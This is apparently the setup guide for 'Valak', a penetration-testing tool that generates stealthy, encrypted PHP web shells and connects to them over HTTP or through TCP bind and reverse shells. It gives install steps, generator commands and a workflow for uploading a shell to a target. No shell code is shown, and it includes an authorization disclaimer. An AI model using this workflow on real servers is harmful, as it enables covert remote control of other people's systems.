# Setup Guide

## Installation

### Prerequisites

- Python 3.8 or higher
- pip (Python package manager)
- Internet connection for downloading dependencies

### Step 1: Clone or Download

```bash
git clone https://github.com/yourusername/valak.git
cd valak
```

Or download and extract the ZIP file.

### Step 2: Install Dependencies

```bash
pip install -r requirements.txt
```

This will install:
- `requests` - HTTP client library
- `rich` - Terminal formatting and UI
- `cryptography` - Encryption support (optional but recommended)

### Step 3: Verify Installation

```bash
python3 lib/crypto_utils.py
```

You should see:
```
Crypto Utils Self-Test
============================================================
[+] Testing AES-GCM...
    [OK] AES-GCM
[+] Testing AES-CBC...
    [OK] AES-CBC
[+] Testing XOR...
    [OK] XOR
[+] Testing RSA key generation...
    [OK] RSA
[PASS] All tests passed!
```

### Step 4: Test Generator

```bash
python3 generate_multi.py test123 /tmp/test.php --language php
```

Expected output:
```
[+] Generated stealth PHP shell
[+] Password: 'test123'
[+] Output: /tmp/test.php (XXX bytes)
...
```

## Quick Test

### 1. Generate a Test Shell

```bash
python3 generate_multi.py mypassword shell.php --type encrypted
```

### 2. Set Up Local Test Server (Optional)

If you want to test locally:

```bash
# In the directory containing shell.php
python3 -m http.server 8000
```

### 3. Connect with Valak Client

```bash
python3 valak.py http://localhost:8000/shell.php --encrypt --password mypassword
```

## Configuration

### Python Environment

For isolated environment (recommended):

```bash
# Create virtual environment
python3 -m venv venv

# Activate (Linux/Mac)
source venv/bin/activate

# Activate (Windows)
venv\Scripts\activate

# Install dependencies
pip install -r requirements.txt
```

### Optional Dependencies

For additional features:

```bash
# Install development tools
pip install pylint black isort

# Install testing tools
pip install pytest
```

## Platform-Specific Notes

### Linux/macOS

All features fully supported. No additional setup required.

### Windows

- Use PowerShell or Command Prompt
- Some modules may have limited functionality
- Ensure Python is in your PATH

### Docker (Alternative Installation)

```dockerfile
FROM python:3.11-slim

WORKDIR /app
COPY requirements.txt .
RUN pip install -r requirements.txt

COPY . .

CMD ["python3", "valak.py", "--help"]
```

Build and run:
```bash
docker build -t valak .
docker run -it valak
```

## Troubleshooting

### "cryptography module not available"

Install cryptography package:
```bash
pip install cryptography
```

### "Module 'X' not found"

Ensure you're running from the project root directory:
```bash
cd /path/to/valak
python3 generate_multi.py --help
```

### Import Errors

If you get import errors, ensure all `__init__.py` files exist:
```bash
touch generators/__init__.py
touch modules/__init__.py
touch lib/__init__.py
```

### Permission Denied (shellconnect.py)

Make sure the script is executable:
```bash
chmod +x shellconnect.py
```

## Usage Workflow

### 1. Generate Shell
```bash
python3 generate_multi.py <password> <output> [options]
```

### 2. Deploy Shell
Upload the generated shell to your target (with authorization).

### 3. Connect
```bash
# HTTP shell
python3 valak.py <url> --password <password>

# TCP shell (bind)
python3 shellconnect.py --bind <host>:<port> --password <password>

# TCP shell (reverse)
python3 shellconnect.py --listen <host>:<port> --password <password>
```

## Next Steps

- Read [GENERATORS.md](GENERATORS.md) for shell generation options
- Read [VALAK.md](VALAK.md) for client features
- Read [MODULES.md](MODULES.md) for operation modules

## Security Recommendations

1. **Always use encryption** (`--type encrypted`)
2. **Use strong passwords** (16+ characters)
3. **Use HTTPS** for HTTP shells when possible
4. **Clean up** generated shells after testing
5. **Rotate passwords** regularly
6. **Test in authorized** environments only

## Support

For issues or questions:
1. Check the documentation in `docs/`
2. Review code comments in source files
3. Check error messages carefully

## Updates

To update to the latest version:

```bash
git pull origin main
pip install -r requirements.txt --upgrade
```

---

**Remember**: Only use on systems you own or have explicit permission to test.
